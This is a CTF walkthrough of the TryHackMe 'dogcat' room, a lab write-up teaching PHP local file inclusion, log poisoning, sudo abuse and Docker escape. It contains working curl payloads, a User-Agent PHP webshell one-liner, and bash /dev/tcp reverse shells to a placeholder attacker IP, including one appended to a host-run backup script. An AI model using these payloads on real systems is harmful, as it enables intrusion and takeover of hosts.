# dogcat

![92 dogcat](../assets/dogcat.jpg)

- **Room:** https://tryhackme.com/room/dogcat
- **Difficulty:** Medium
- **Duration:** 75 min
- **Type:** CTF — single vulnerable Linux machine (PHP LFI, Docker container escape), 4 flags
- **Creator:** jammy (single-source attribution from one public walkthrough; not confirmed on the official room card)
- **Official description:** "I made a website where you can look at pictures of dogs and/or cats! Exploit a PHP application via LFI and break out of a docker container."

## Learning objectives

*Inferred from the room's tasks and the exploit chain — the official room does not publish a separate objectives list.*

- Enumerate ports and services with Nmap and web content with Gobuster.
- Recognise a PHP `include()` driven by user input as a Local File Inclusion (LFI) vulnerability.
- Bypass a keyword check (`dog`/`cat` must appear in the input) with a valid prefix plus path traversal.
- Use the `php://filter` wrapper with Base64 encoding to read PHP source instead of executing it.
- Spot a user-controlled file extension (`ext` parameter) and empty it to read non-PHP files.
- Turn LFI into remote code execution by poisoning the Apache access log via the User-Agent header.
- Catch a reverse shell as `www-data` and stabilise it.
- Enumerate sudo permissions and abuse `sudo env` (GTFOBins) for root inside the container.
- Recognise a Docker container (`.dockerenv`) and escape it through a host-mounted, writable backup script run by a host cron job.

## Tools used

OpenVPN, Nmap, Gobuster, curl / browser, Burp Suite (optional, for editing the User-Agent), Base64 decoding, Netcat, PHP reverse shell or Bash `/dev/tcp` reverse shell, `sudo -l`, GTFOBins as a reference, `find` for flag hunting.

## Diagrams

### The attack chain — LFI to host root, four flags

```mermaid
flowchart LR
    A[Nmap<br/>22 / 80 Apache + PHP] --> B[?view=dog<br/>include dog.php]
    B --> C[LFI<br/>dog prefix + traversal]
    C --> D[php://filter Base64<br/>read flag.php + index.php]
    D --> E[Flag 1]
    D --> F[ext parameter<br/>empty it: read any file]
    F --> G[Poison access.log<br/>User-Agent PHP]
    G --> H[RCE / reverse shell<br/>www-data]
    H --> I[Flag 2<br/>/var/www/]
    H --> J[sudo env /bin/sh<br/>root in container]
    J --> K[Flag 3<br/>container /root]
    J --> L[.dockerenv<br/>writable /opt/backups/backup.sh]
    L --> M[Host cron runs it<br/>reverse shell from host]
    M --> N[Flag 4<br/>host /root]
```

*Diagram: each flag sits behind the next boundary — web source, web-server user, container root, host root. Diagram created for this writeup.*

### How the two LFI bypasses work

```mermaid
flowchart TD
    A[view parameter] --> B{Contains dog or cat?}
    B -->|No| C[only dogs or cats allowed]
    B -->|Yes| D[include view + ext<br/>ext defaults to .php]
    D --> E[dog/../../../../etc/passwd<br/>becomes passwd.php — fails]
    E --> F[Bypass 1: php://filter<br/>Base64-encode PHP source]
    E --> G[Bypass 2: ext empty<br/>include the file as-is]
    F --> H[flag.php and index.php source]
    G --> I[/etc/passwd, access.log]
    I --> J[Log poisoning to RCE]
```

*Diagram: the keyword check is satisfied by a `dog/` prefix, the forced `.php` extension is beaten either by the filter wrapper (for PHP source) or by emptying `ext` (for everything else). Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP and `<ATTACKER_IP>` with your VPN/tun0 IP. Only scan targets you are authorised to test.

### 1. Enumerate

```bash
nmap -sC -sV <TARGET_IP>
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html
```

Open ports: 22/tcp SSH and 80/tcp HTTP (Apache, PHP). Gobuster finds `/index.php`, `/dog.php`, `/cat.php`, and — interestingly — `/flag.php`, which returns a blank page when requested directly (it is PHP, so it executes rather than displaying its contents).

The site itself is a picture gallery: `http://<TARGET_IP>/?view=dog` shows a dog, `?view=cat` shows a cat. That pattern strongly suggests the `view` value flows into a PHP `include()` with `.php` appended — `dog` becomes `dog.php`.

### 2. Confirm the LFI and read flag 1

Plain traversal is rejected because the input must contain `dog` or `cat` ("only dogs or cats allowed"). Keeping a valid prefix and traversing after it gets past the check, and the error message leaks the include logic:

```bash
curl "http://<TARGET_IP>/?view=dog/../../../../../../../etc/passwd"
# Warning: include(dog/../../../../../../../etc/passwd.php): failed to open stream
#   in /var/www/html/index.php on line 24
```

Two facts confirmed: user input reaches `include()`, and `.php` is appended to whatever we supply. To read PHP files as source instead of executing them, use the `php://filter` wrapper to Base64-encode the file on the way out, then decode it locally:

```bash
curl "http://<TARGET_IP>/?view=php://filter/convert.base64-encode/resource=dog/../flag"
# copy the Base64 blob from the response, then:
echo '<BASE64_BLOB>' | base64 -d
```

That decodes to the contents of `flag.php`, including **flag 1**. Do the same for `index` to read the application logic:

```bash
curl "http://<TARGET_IP>/?view=php://filter/convert.base64-encode/resource=dog/../index"
echo '<BASE64_BLOB>' | base64 -d
```

The source shows why the earlier attempts behaved as they did: the code checks that `view` contains `dog` or `cat`, and the appended extension comes from a second GET parameter, `ext`, which defaults to `.php` when not supplied. That gives the second bypass — set `ext` empty and any file can be included as-is:

```bash
curl "http://<TARGET_IP>/?view=dog/../../../../../../../etc/passwd&ext="
```

`/etc/passwd` comes back in full: unrestricted LFI confirmed.

**Answer — flag 1: Verify in lab** (read it with `cat /var/www/html/flag.php` once you have a shell, or decode it via the filter payload above).

### 3. LFI to RCE — Apache log poisoning

Apache logs every request, including the User-Agent header, in `/var/log/apache2/access.log` — and the LFI can read that log:

```bash
curl "http://<TARGET_IP>/?view=dog/../../../../../../../var/log/apache2/access.log&ext="
```

So plant PHP in the log first, then include the log to execute it. Send one request with a PHP one-liner as the User-Agent (in Burp Repeater, or with curl):

```bash
curl -A "<?php system(\$_GET['cmd']); ?>" "http://<TARGET_IP>/"
```

Now re-include the log and pass a command; the logged PHP runs as the web-server user:

```bash
curl "http://<TARGET_IP>/?view=dog/../../../../../../../var/log/apache2/access.log&ext=&cmd=id"
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE as `www-data` confirmed. Upgrade to a reverse shell: start a listener, then use the `cmd` parameter to run a Bash reverse shell (URL-encode the payload, or use a PHP reverse shell hosted on your machine and fetched with `curl`):

```bash
nc -lvnp 4444
# via the poisoned log, cmd=bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'
```

Stabilise the shell if needed:

```bash
script -qc /bin/bash /dev/null
# or: python3 -c 'import pty; pty.spawn("/bin/bash")'  (python may not be installed)
```

### 4. Flag 2 — as www-data

```bash
id
ls -la /var/www/html
cat /var/www/html/flag.php
find / -name "*flag*" 2>/dev/null
cat /var/www/flag2_QMW7JvaY2LvK.txt
```

The randomised filename in `/var/www/` is why `find` matters — you cannot guess it from the web root listing alone.

**Answer — flag 2: Verify in lab** (`cat /var/www/flag2_QMW7JvaY2LvK.txt`).

### 5. Flag 3 — sudo env, root in the container

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/env
```

`www-data` may run `/usr/bin/env` as root with no password, and `env` can spawn a shell — a textbook GTFOBins entry:

```bash
sudo env /bin/sh
id
cat /root/flag3.txt
```

**Answer — flag 3: Verify in lab** (`cat /root/flag3.txt`).

But check where "root" actually is:

```bash
ls -la /
# .dockerenv present — this is a Docker container, not the host
```

### 6. Flag 4 — escape the container via the backup script

Enumerate what is mounted in from the host and what is writable:

```bash
mount
ls -la /opt/backups
cat /opt/backups/backup.sh
# tar cf /root/container/backup/backup.tar /root/container
```

`/opt/backups` is shared with the host, `backup.sh` is writable from inside the container, and the script references a host-only path (`/root/container/...`) — it is run regularly on the **host**, as root, almost certainly by cron. Append a reverse shell to it, listen, and wait for the host to execute it:

```bash
echo "bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1" >> /opt/backups/backup.sh
nc -lvnp 4444
# wait a few minutes for the host cron job to fire
```

The callback this time is a root shell on the host itself, outside the container. Note the running `backup.sh` inside the container would fail on the tar path — that error is expected; it is the host's scheduled run that matters.

```bash
id
hostname
cat /root/flag4.txt
```

**Answer — flag 4: Verify in lab** (`cat /root/flag4.txt` on the host, after the container escape — same path as flag 3, different filesystem).

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | What is flag 1? | Verify in lab — `cat /var/www/html/flag.php` |
| 1 | What is flag 2? | Verify in lab — `cat /var/www/flag2_QMW7JvaY2LvK.txt` |
| 1 | What is flag 3? | Verify in lab — `cat /root/flag3.txt` (inside the container) |
| 1 | What is flag 4? | Verify in lab — `cat /root/flag4.txt` (on the host, after escaping the container) |

Note: 4 entries — 4 scored flags, no no-answer tasks. Verification: slug `dogcat`, Medium, 75 min verified against Bharat's completed-list card. Flag values are deliberately not reproduced here — each is marked Verify in lab with the exact `cat` path, so read them from the live machine. Creator "jammy" is a single-source attribution from one public walkthrough and was not confirmed on the official room card. Flags 3 and 4 share the `/root/` directory name but live on different filesystems (container vs host); flag 2's filename carries a random suffix (`flag2_QMW7JvaY2LvK.txt`), so locate it with `find` rather than guessing.

## Key takeaways

- **Never pass user input to `include()`.** The whole chain starts there; an allowlist mapping `dog`/`cat` to fixed files would have stopped it at step one.
- **Substring checks are not validation.** Requiring the input to *contain* `dog` was satisfied by a `dog/` prefix in front of a traversal payload.
- **Forced extensions cut both ways.** Appending `.php` blocked plain file reads, but `php://filter` Base64 encoding read PHP source anyway, and the user-controlled `ext` parameter removed the extension entirely.
- **Logs are an attack surface.** Anything an attacker controls that gets logged (User-Agent, Referer, URL) becomes code if the log can later be included or executed.
- **`sudo` rules for shell-capable binaries are root.** `NOPASSWD: /usr/bin/env` looks harmless; GTFOBins turns it into a root shell in one command.
- **Container root is not host root — but shared writable paths bridge them.** A host cron job executing a script writable from inside the container is a complete container escape; never mount host-executed scripts writable into containers.

## Sources

- Official room: https://tryhackme.com/room/dogcat
